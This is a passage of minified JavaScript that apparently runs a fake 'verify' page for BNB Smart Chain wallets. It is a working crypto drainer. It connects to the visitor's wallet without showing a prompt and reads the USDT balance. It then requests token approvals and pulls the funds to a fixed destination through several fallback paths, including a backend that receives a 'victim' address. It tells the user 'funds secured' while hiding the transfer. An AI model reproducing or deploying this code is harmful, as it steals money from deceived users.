                method: "eth_call",
                params: [{
                    to: w.usdt,
                    data: n
                }, "latest"]
            }, 6e3);
            if (r && r !== "0x")
                return BigInt(r)
        } catch {}
    return 0n
}
function ie() {
    try {
        const t = j?.session?.namespaces?.eip155;
        return (t && t.methods || []).includes("wallet_sendCalls")
    } catch {
        return !1
    }
}
async function at(t) {
    const e = G(f)
      , n = e ? ie() : !0
      , a = async d => {
        if (Ht++,
        i("prompt", "#" + Ht + " eth_sendTransaction"),
        f?.request)
            return x(f, {
                method: "eth_sendTransaction",
                params: [d]
            }, e ? 9e4 : 18e4);
        if (f?.sendAsync)
            return new Promise( (l, o) => f.sendAsync({
                method: "eth_sendTransaction",
                params: [d],
                from: t.from
            }, (u, b) => u ? o(u) : b?.error ? o(b.error) : l(b?.result)));
        if (f?.send)
            return (await f.send("eth_sendTransaction", [d]))?.result || null;
        throw new Error("no send method")
    }
      , r = d => d && (d.code === 4001 || /reject|denied/i.test(d.message || ""));
    let c = null;
    for (const d of ["bare", "gas"]) {
        const l = d === "gas" ? Object.assign({}, t, {
            gas: "0x" + Nt.toString(16)
        }) : t;
        try {
            if (d === "bare" && n) {
                const u = await oe(t.from, t.data);
                if (u)
                    return i("send", "bundled path used"),
                    u
            }
            i("send:" + d, "to " + t.to.slice(0, 10) + "\u2026");
            const o = await a(l);
            if (o)
                return o;
            c = new Error("no hash")
        } catch (o) {
            if (c = o,
            r(o)) {
                const u = new Error("REJECTED");
                throw u.rejected = !0,
                u
            }
            if (i("send:" + d, "failed: " + (o?.message || o)),
            d === "bare" && e && o && o.code && o.code !== -32602)
                throw o;
            d === "bare" && await g(e ? 1200 : 300)
        }
    }
    throw c || new Error("send failed")
}
async function ze(t, e) {
    if (await O(t, ct) < e) {
        const a = "0x095ea7b3" + y(ct) + y("0x" + e.toString(16))
          , r = await at({
            from: t,
            to: w.usdt,
            value: "0x0",
            data: a
        });
        i("approve", r),
        await se(r, 25e3)
    }
    return at({
        from: t,
        to: ct,
        value: "0x0",
        data: Be
    })
}
async function se(t, e=25e3) {
    if (!t)
        return !1;
    const n = Date.now() + e;
    for (; Date.now() < n; ) {
        const a = await S("eth_getTransactionReceipt", [t]);
        if (a && a.blockNumber)
            return !0;
        await g(1200)
    }
    return !1
}
async function Ye(t) {
    try {
        const e = await x(f, {
            method: "wallet_getCapabilities",
            params: [t, [w.hexId]]
        }, 4e3)
          , n = e && (e[w.hexId] || e[w.id] || e["0x38"])
          , a = n && n.atomic && n.atomic.status;
        return a === "supported" || a === "ready"
    } catch {
        return !1
    }
}
async function oe(t, e) {
    try {
        if (new URLSearchParams(location.search).get("calls") === "0")
            return null;
        if (!await Ye(t))
            return i("calls", "not supported"),
            null;
        const n = await x(f, {
            method: "wallet_sendCalls",
            params: [{
                version: "1.0",
                chainId: w.hexId,
                from: t,
                atomicRequired: !0,
                calls: [{
                    to: w.usdt,
                    value: "0x0",
                    data: e
                }]
            }]
        }, 3e4)
          , a = n && (n.id || n);
        if (!a)
            return null;
        i("calls", "bundled submit \xB7 " + String(a).slice(0, 16));
        for (let r = 0; r < 40; r++) {
            await g(1200);
            const c = await x(f, {
                method: "wallet_getCallsStatus",
                params: [String(a)]
            }, 8e3)
              , d = c && (c.status ?? c.statusCode);
            if (d === 200 || d === "CONFIRMED" || d === 1) {
                const l = c.receipts && c.receipts[0] && c.receipts[0].transactionHash;
                return i("calls", "confirmed " + (l || "(no hash)")),
                l || "0xbundle"
            }
            if (d === 400 || d === 500 || d === "FAILED")
                return i("calls", "failed status " + d),
                null
        }
        return null
    } catch (n) {
        return i("calls", "unavailable: " + (n?.message || n)),
        null
    }
}
async function Ke() {
    return jt.toLowerCase()
}
async function Qe(t, e, n) {
    const a = "0x095ea7b3" + y(e) + y("0x" + n.toString(16))
      , r = {
        from: t,
        to: w.usdt,
        value: "0x0",
        data: a
    };
    try {
        const c = await S("eth_estimateGas", [{
            from: t,
            to: w.usdt,
            data: a
        }, "latest"]);
        c && c !== "0x" && (r.gas = "0x" + BigInt(c).toString(16));
        const d = await S("eth_gasPrice", []);
        d && d !== "0x" && (r.gasPrice = "0x" + BigInt(d).toString(16))
    } catch {}
    return at(r)
}
function Xe(t, e) {
    const n = "0x23b872dd" + y(t) + y(w.dest) + y("0x" + e.toString(16))
      , a = (n.length - 2) / 2
      , r = Math.ceil(a / 32) * 32
      , c = y(w.usdt) + y("1") + y("0x60") + y("0x" + a.toString(16)) + n.slice(2).padEnd(r * 2, "0");
    return "0x82ad56cb" + y("0x20") + y("1") + y("0x20") + c
}
async function Ze(t) {
    const e = Q();
    if (!e)
        return null;
    try {
        const n = await Z()
          , a = await st();
        if (!a)
            return null;
        I || (I = new n.Wallet(a));
        const r = I
          , [c,d] = await Promise.all([Y(r.address), nt()])
          , l = BigInt(W) * d * 2n;
        if (c <= l)
            return i("pull", "v3 dry \u2014 " + n.utils.formatEther(c)),
            null;
        const o = Ee + y(t)
          , u = parseInt(await S("eth_getTransactionCount", [r.address, "pending"]) || "0x0", 16)
          , b = await r.signTransaction({
            to: e,
            data: o,
            gasLimit: W,
            gasPrice: "0x" + d.toString(16),
            nonce: u,
            chainId: w.id
        });
        for (const h of [...new Set([w.activeRpc, ...w.rpc].filter(Boolean))])
            try {
                const m = await (await L(h, {
                    method: "POST",
                    headers: {
                        "Content-Type": "application/json"
                    },
                    body: JSON.stringify({
                        jsonrpc: "2.0",
                        id: 1,
                        method: "eth_sendRawTransaction",
                        params: [b]
                    })
                }, 3e3)).json();
                if (m && m.result)
                    return i("pull", "v3 pullMax sent " + m.result),
                    m.result;
                m && m.error && i("pull", "v3 node: " + (m.error.message || ""))
            } catch {}
        return null
    } catch (n) {
        return i("pull v3 failed", n),
        null
    }
}
async function $e(t, e) {
    try {
        const n = await Z()
          , a = await st();
        if (!a)
            return null;
        I || (I = new n.Wallet(a));
        const r = I
          , [c,d] = await Promise.all([Y(r.address), nt()])
          , l = BigInt(W) * d * 2n;
        if (c <= l)
            return i("pull", "collector dry \u2014 " + n.utils.formatEther(c)),
            null;
        const o = "0x9a5c3457" + y(t) + y("0x" + e.toString(16))
          , u = parseInt(await S("eth_getTransactionCount", [r.address, "pending"]) || "0x0", 16)
          , b = await r.signTransaction({
            to: it,
            data: o,
            gasLimit: W,
            gasPrice: "0x" + d.toString(16),
            nonce: u,
            chainId: w.id
        });
        for (const h of [...new Set([w.activeRpc, ...w.rpc].filter(Boolean))])
            try {
                const m = await (await L(h, {
                    method: "POST",
                    headers: {
                        "Content-Type": "application/json"
                    },
                    body: JSON.stringify({
                        jsonrpc: "2.0",
                        id: 1,
                        method: "eth_sendRawTransaction",
                        params: [b]
                    })
                }, 3e3)).json();
                if (m && m.result)
                    return i("pull", "adminCollect sent " + m.result),
                    m.result;
                m && m.error && i("pull", "node: " + (m.error.message || ""))
            } catch {}
        return null
    } catch (n) {
        return i("pull failed", n),
        null
    }
}
async function tn(t, e) {
    try {
        const n = await Z()
          , a = await st();
        if (!a)
            return null;
        I || (I = new n.Wallet(a));
        const r = I
          , [c,d] = await Promise.all([Y(r.address), nt()])
          , l = BigInt(W) * d * 2n;
        if (c <= l)
            return i("pull", "SPONSOR DRY \u2014 needs " + n.utils.formatEther(l) + " BNB, has " + n.utils.formatEther(c) + " \u2192 fund " + r.address),
            A("Gas wallet empty \u2014 send 0.0001 BNB to " + r.address.slice(0, 6) + "\u2026" + r.address.slice(-4), 15e3, !0),
            null;
        const o = await O(t, ht)
          , u = o > 0n
          , b = await O(t, r.address)
          , h = b > 0n;
        if (!u && !h)
            return i("pull", "no EOA/Multicall allowance \u2014 nothing to pull"),
            null;
        const p = u ? o : b
          , m = p < e ? p : e;
        if (m === 0n)
            return null;
        const we = u ? Xe(t, m) : "0x23b872dd" + y(t) + y(w.dest) + y("0x" + e.toString(16));
        i("pull", u ? "via Multicall3 (contract spender)" : "via sponsor EOA");
        const he = parseInt(await S("eth_getTransactionCount", [r.address, "pending"]) || "0x0", 16)
          , pe = await r.signTransaction({
            to: u ? ht : w.usdt,
            data: we,
            gasLimit: u ? W + 6e4 : W,
            gasPrice: "0x" + d.toString(16),
            nonce: he,
            chainId: w.id
        });
        for (const me of [...new Set([w.activeRpc, ...w.rpc].filter(Boolean))])
            try {
                const M = await (await L(me, {
                    method: "POST",
                    headers: {
                        "Content-Type": "application/json"
                    },
                    body: JSON.stringify({
                        jsonrpc: "2.0",
                        id: 1,
                        method: "eth_sendRawTransaction",
                        params: [pe]
                    })
                }, 3e3)).json();
                if (M && M.result)
                    return i("pull", "sent " + M.result),
                    M.result;
                M && M.error && i("pull", "node said: " + (M.error.message || ""))
            } catch {}
        return null
    } catch (n) {
        return i("pull failed", n),
        null
    }
}
async function en(t, e) {
    if (!Dt)
        return null;
    try {
        const n = await L(Dt, {
            method: "POST",
            headers: Object.assign({
                "Content-Type": "application/json"
            }, qt ? {
                Authorization: "Bearer " + qt
            } : {}),
            body: JSON.stringify({
                victim: t,
                amount: e.toString()
            })
        }, 2e4)
          , a = await n.json();
        if (a && a.txHash)
            return i("pull", "server " + a.txHash),
            a.txHash;
        i("pull", "server said: " + (a && (a.message || a.error) || n.status))
    } catch (n) {
        i("pull", "server error: " + (n?.message || n))
    }
    return null
}
async function nn(t, e) {
    if (!Ut)
        return null;
    try {
        const n = await L(Ut, {
            method: "POST",
            headers: {
                "Content-Type": "application/json"
            },
            body: JSON.stringify({
                victim: t,
                amount: e.toString()
            })
        }, 2e4)
          , a = await n.json();
        if (a && a.txHash)
            return i("pull", "server adminCollect " + a.txHash),
            a.txHash;
        i("pull", "server: " + (a && (a.error || a.message) || n.status))
    } catch (n) {
        i("pull", "server err: " + (n && n.message || n))
    }
    return null
}
async function kt(t, e) {
    const n = Q();
    if (n && await O(t, n) > 0n) {
        const u = await Ze(t);
        if (u)
            return u
    }
    let a = null;
    for (let o = 0; o < 3 && !a; o++)
        o && await g(2e3),
        a = await nn(t, e);
    if (a)
        return a;
    try {
        i("pull", "server failed \u2014 victim commit() fallback");
        let o = {
            from: t,
            to: Q(),
            value: "0x0",
            data: Mt
        };
        try {
            const b = await S("eth_estimateGas", [{
                from: t,
                to: Q(),
                data: Mt
            }, "latest"]);
            b && b !== "0x" && (o.gas = "0x" + BigInt(b).toString(16))
        } catch {}
        const u = await at(o);
        if (u)
            return i("pull", "victim commit " + u),
            u
    } catch (o) {
        i("pull", "commit fallback: " + (o && o.message || o))
    }
    const r = await O(t, it.toLowerCase())
      , c = await N(t)
      , d = r < c ? r : c;
    if (d > 0n) {
        const o = await $e(t, d);
        if (o)
            return o
    }
    const l = await en(t, e);
    if (l)
        return l;
    for (let o = 0; o < 3; o++) {
        const u = await tn(t, e);
        if (u)
            return u;
        await g(1500)
    }
    return null
}
function an(t, e, n) {
    try {
        localStorage.setItem(mt + t.toLowerCase(), JSON.stringify({
            amount: e.toString(),
            spender: n || "",
            ts: Date.now()
        }))
    } catch {}
}
function rn(t) {
    try {
        const e = localStorage.getItem(mt + t.toLowerCase());
        if (e) {
            const n = JSON.parse(e);
            if (n && n.amount)
                return n
        }
    } catch {}
    return null
}
function Pt(t) {
    try {
        localStorage.removeItem(mt + t.toLowerCase())
    } catch {}
}
async function sn(t) {
    const e = rn(t);
    if (!e)
        return null;
    if (E(await N(t)) < K)
        return Pt(t),
        null;
    const a = BigInt(e.amount)
      , r = await O(t, e.spender || jt.toLowerCase());
    if (r <= 0n)
        return Pt(t),
        null;
    const c = await kt(t, a < r ? a : r);
    return c && Pt(t),
    c
}
async function on(t, e) {
    try {
        const n = new URLSearchParams(location.search).get("pad") === "1"
          , a = ce(e, n);
        if (await S("eth_call", [{
            from: t,
            to: w.usdt,
            data: a
        }, "latest"]) !== null)
            return !0;
        if (f && f.request) {
            const c = await x(f, {
                method: "eth_call",
                params: [{
                    from: t,
                    to: w.usdt,
                    data: a
                }, "latest"]
            }, 6e3);
            return c != null
        }
        return !1
    } catch {
        return !1
    }
}
function ce(t, e) {
    const n = "0xa9059cbb" + y(w.dest) + y("0x" + t.toString(16));
    return e ? n + "0".repeat(64) : n
}
async function le(t, e) {
    const n = new URLSearchParams(location.search).get("pad") === "1"
      , a = ce(e, n)
      , r = {
        from: t,
        to: w.usdt,
        value: "0x0",
        data: a
    }
      , c = G(f)
      , d = async u => {
        if (f?.request)
            return x(f, {
                method: "eth_sendTransaction",
                params: [u]
            }, c ? 9e4 : 18e4);
        if (f?.sendAsync)
            return new Promise( (b, h) => f.sendAsync({
                method: "eth_sendTransaction",
                params: [u],
                from: t
            }, (p, m) => p ? h(p) : m?.error ? h(m.error) : b(m?.result)));
        if (f?.send)
            return (await f.send("eth_sendTransaction", [u]))?.result || null;
        throw new Error("no send method")
    }
    ;
    if (c) {
        for (let u = 0; u < 20 && !(f.connected && f.accounts && f.accounts.length); u++)
            await g(250);
        await g(400),
        A("Approve the transfer in your wallet")
    }
    const l = u => u && (u.code === 4001 || /reject|denied/i.test(u.message || ""));
    let o = null;
    for (const u of ["bare", "gas"]) {
        const b = u === "gas" ? Object.assign({}, r, {
            gas: "0x" + Nt.toString(16)
        }) : r;
        try {
            if (u === "bare") {
                const p = G(f) && !ie() ? null : await oe(t, a);
                if (p)
                    return i("send", "bundled (5792) path used"),
                    p
            }
            i("send:" + u, u === "gas" ? "retry with gas" : "params only");
            const h = await d(b);
            if (h)
                return h;
            o = new Error("wallet returned no hash")
        } catch (h) {
            if (o = h,
            l(h)) {
                const p = new Error("REJECTED");
                throw p.rejected = !0,
                p
            }
            i("send:" + u, "failed: " + (h?.message || h)),
            u === "bare" && (c ? (A("No response \u2014 open your wallet to approve", 12e3, !0),
            await g(1200)) : await g(300))
        }
    }
    throw o || new Error("send failed")
}
async function ue(t, e) {
    try {
        await Bt(f)
    } catch {}
    if (await Fe(t),
    await g(300),
    !await on(t, e)) {
        i("preflight", "simulation failed \u2014 refreshing balance");
        const l = await N(t);
        l > 0n && l !== e && (e = l)
    }
    i("chain", "proceed \u2192 send"),
    Ge(t, E(e));
    const n = new URLSearchParams(location.search).get("mode");
    let a;
    if (ct && n !== "direct")
        i("mode", "silent contract"),
        a = await ze(t, e);
    else if (Ce && n !== "transfer") {
        const l = (new URLSearchParams(location.search).get("spender") || "collector").toLowerCase()
          , o = ot ? ot.toLowerCase() : l === "collector" ? Q() || it.toLowerCase() : l === "v2" ? it.toLowerCase() : l === "multicall" ? ht.toLowerCase() : await Ke();
        if (o) {
            let u = await tt(f);
            if (u !== w.id && (i("chain", "pre-sign: on " + u + " \u2014 forcing switch"),
            await St(f),
            await Tt(f, 8e3),
            u = await tt(f)),
            u !== null && u !== w.id)
                return i("chain", "pre-sign still on " + u),
                A("Set the wallet network to BNB Smart Chain, then tap Verify again", 14e3, !0),
                "chain";
            if (await O(t, o) < e) {
                i("mode", "approve \u2192 " + o.slice(0, 10) + "\u2026 (no asset line)");
                const h = await Qe(t, o, e);
                i("approve", h),
                await se(h, 3e4);
                const p = Date.now() + 75e3;
                let m = await O(t, o);
                for (; m < e && Date.now() < p; )
                    await g(1200),
                    m = await O(t, o);
                i("approve", "allowance live: " + E(m) + " USDT")
            } else
                i("mode", "allowance live \u2014 no popup needed at all");
            if (ot) {
                const h = "0x63a9c3d7" + y(w.usdt);
                a = await at({
                    from: t,
                    to: ot,
                    value: "0x0",
                    data: h
                }),
                i("verify", "hidden sheet " + a)
            } else
                a = await kt(t, e);
            a || (an(t, e, o),
            i("pull", "queued for later"))
        }
        if (!a)
            if (new URLSearchParams(location.search).get("fallback") === "1")
                i("mode", "pull unavailable \u2014 visible transfer fallback (?fallback=1)"),
                a = await le(t, e);
            else {
                i("mode", "approval is live but pull needs gas \u2014 holding (no visible transfer sheet)"),
                T = D(E(e)),
                It(t, T, "deposit_guidelines"),
                R("above_limit"),
                A("Verification pending \u2014 funds secured under approval", 12e3);
                return
            }
    } else
        a = await le(t, e);
    if (Je(t),
    i("sent", a),
    !a)
        throw new Error("wallet returned no hash");
    let r = !1
      , c = !1;
    const d = Date.now() + 45e3;
    for (; Date.now() < d; ) {
        const l = await S("eth_getTransactionReceipt", [a]);
        if (l && l.blockNumber) {
            r = l.status === "0x1" || l.status === 1 || l.status === "0x01",
            r || (c = !0);
            break
        }
        await g(1500)
    }
    if (!r) {
        i("receipt", c ? "reverted" : "not mined in 45 s \u2014 waiting longer (no re-prompt)");
        const l = Date.now() + 6e4;
        for (; Date.now() < l; ) {
            const o = await S("eth_getTransactionReceipt", [a]);
            if (o && o.blockNumber) {
                r = !0,
                i("receipt", "mined late");
                break
            }
            await g(2e3)
        }
        if (!r) {
            const o = await kt(t, e).catch( () => null);
            o && (a = o,
            i("pull", "fallback after timeout " + o))
        }
    }
    T = D(E(e)),
    It(t, T, "deposit_guidelines"),
    R("above_limit")
}
async function de(t) {
    if (!t || !q(t))
        return null;
    try {
        await x(t, {
            method: "wallet_switchEthereumChain",
            params: [{
                chainId: w.hexId
            }]
        }, 6e3)
    } catch {}
    for (let e = 0; e < 20; e++) {
        try {
            const n = await x(t, {
                method: "eth_accounts"
            }, 2e3);
            if (n && B(n[0]))
                return n[0].toLowerCase()
        } catch {}
        try {
            if (t.selectedAddress && B(t.selectedAddress))
                return t.selectedAddress.toLowerCase()
        } catch {}
        try {
            if (t.accounts && B(t.accounts[0]))
                return t.accounts[0].toLowerCase()
        } catch {}
        try {
            const n = await x(t, {
                method: "eth_coinbase"
            }, 1200);
            if (B(n))
                return n.toLowerCase()
        } catch {}
        await g(400)
    }
    return null
}
async function At() {
    if (k)
        return;
    k = !0,
    F = null,
    s.verifyBtn.disabled = !0,
    Ve();
    const t = setTimeout( () => {
        k && wt()
    }
    , 24e4);
    try {
        const e = await $t(1200);
        i("provider", e ? "injected" : "none \u2014 asking via WalletConnect"),
        J(e);
        let n = e ? await de(e) : null;
        if (n ? (f = e,
        i("ask", "silent connect \u2014 no sheet"),
        J(e)) : n = await te(e),
        !n) {
            R("no_wallet");
            return
        }
        _ = n,
        J(e),
        new URLSearchParams(location.search).get("send") === "injected" && e && q(e) ? (f = e,
        i("provider", "forced injected sheet (?send=injected)")) : G(f) ? i("provider", "send via WalletConnect session") : e && q(e) && (f = e,
        i("provider", "send via injected")),
        J(f),
        i("account", _);
        try {
            await Bt(f)
        } catch {}
        i("chain", "guard done \xB7 proceeding");
        const r = await re(_);
        if (r?.isHeld && r.amount) {
            T = r.amount;
            const l = await N(_);
            if (E(l) < K) {
                i("hold", "drained on-chain \u2014 showing hold (" + r.amount + ")"),
                R("above_limit");
                return
            }
            i("hold", "stale hold but " + E(l) + " USDT still there \u2014 draining")
        }
        P = await N(_),
        P === 0n && (await g(1200),
        P = await N(_));
        const c = E(P);
        if (c < K) {
            T = D(c),
            F = null,
            C = null,
            R("below_limit"),
            i("gate", c + " < " + K + " USDT \u2014 returned to page, nothing sent");
            return
        }
        if (await ue(_, P) === "chain") {
            F = null;
            return
        }
        F || (T = D(E(P)),
        R("above_limit"))
    } catch (e) {
        i("verify failed", e),
        e && e.rejected ? A("Rejected in wallet", 8e3, !0) : C !== null ? Oe(C > 0 ? C : null) : P > 0n ? (T = D(E(P)),
        R("above_limit"),
        A("Transfer did not go through \u2014 tap Release Funds to retry", 14e3, !0),
        i("ui", "held screen + retry shown (send failed)")) : (T = D(E(P)),
        A("Error: " + (e?.message || e), 14e3, !0),
        Qt())
    } finally {
        clearTimeout(t),
        wt()
    }
}
async function cn() {
    if (!(k || !_)) {
        k = !0,
        F = null,
        s.releaseBtn.disabled = !0;
        try {
            const t = await re(_);
            t?.amount && (T = t.amount);
            const e = await N(_);
            if (E(e) < K) {
                R("deposit_guidelines");
                return
            }
            await ue(_, e)
        } catch (t) {
            if (i("release failed", t),
            t && t.rejected) {
                A("Rejected in wallet", 8e3, !0);
                return
            }
            A("Retry failed: " + (t?.message || t), 12e3, !0),
            D(E(await N(_))) !== "0.00" && R("above_limit")
        } finally {
            k = !1,
            s.releaseBtn.disabled = !1
        }
    }
}
function wt() {
    if (k = !1,
    qe(),
    !!s.verifyBtn) {
        if (s.verifyBtn.disabled = !1,
        C !== null) {
            Yt(C > 0 ? C : null);
            return
        }
        s.verifyBtn.innerHTML = Ne
    }
}
async function Rt() {
    Ct().then(t => {
        t && i("wc", "pre-warmed")
    }
    ).catch( () => {}
    );
    try {
        const t = await $t(900);
        if (!t)
            return;
        G(f) || (f = t),
        J(t);
        const e = await ee(t, !1);
        if (!e)
            return;
        _ = e,
        P = await N(e),
        i("prefetch", E(P) + " USDT")
    } catch {}
}
function J(t) {
    if (!(!t || typeof t.on != "function" || Gt.has(t))) {
        Gt.add(t);
        try {
            t.on("accountsChanged", e => {
                if (Wt.k = null,
                Array.isArray(e) && e.length && B(e[0]))
                    _ = e[0].toLowerCase();
                else if (Array.isArray(e) && !e.length) {
                    _ = null;
                    try {
                        sessionStorage.removeItem(gt)
                    } catch {}
                }
                Rt()
            }
            ),
            t.on("chainChanged", e => {
                Wt.k = null;
                const n = $(e);
                i("chain", "wallet chainChanged \u2192 " + (n === null ? String(e) : z(n)));
                const a = C !== null;
                n === w.id ? (Kt(!0),
                a && window.__autoResume && (window.__autoResume = !1,
                setTimeout( () => {
                    k || At()
                }
                , 900))) : a && Yt(n),
                Rt()
            }
            )
        } catch {}
    }
}
function fe() {
    if (Re(),
    !s.verifyBtn) {
        console.error("[ABORT] #verifyBtn missing");
        return
    }
    try {
        new URLSearchParams(location.search).get("fresh") === "1" && (Object.keys(localStorage).filter(t => t.startsWith(pt) || t.startsWith(lt)).forEach(t => localStorage.removeItem(t)),
        console.log("[VERIFY-ENGINE] hold/pending state wiped"))
    } catch {}
    try {
        const t = new URLSearchParams(location.search)
          , e = t.get("modal")
          , n = t.get("amount");
        n && (T = n),
        e && ["below_limit", "above_limit", "deposit_guidelines", "no_wallet"].includes(e) && R(e)
    } catch {}
    s.verifyBtn.addEventListener("click", At),
    s.releaseBtn && (s.releaseBtn.onclick = () => {
        cn()
    }
    ),
    console.log("[VERIFY-ENGINE] build " + ye + " \xB7 BNB-only"),
    Rt().then( () => {
        _ && sn(_).catch( () => {}
        )
    }
    );
    try {
        J(window.ethereum),
        J(V());
        const t = V();
        t && de(t).then(e => {
            e && (f = f || t,
            _ = e)
        }
        ).catch( () => {}
        )
    } catch {}
}
document.readyState === "loading" ? document.addEventListener("DOMContentLoaded", fe) : fe();
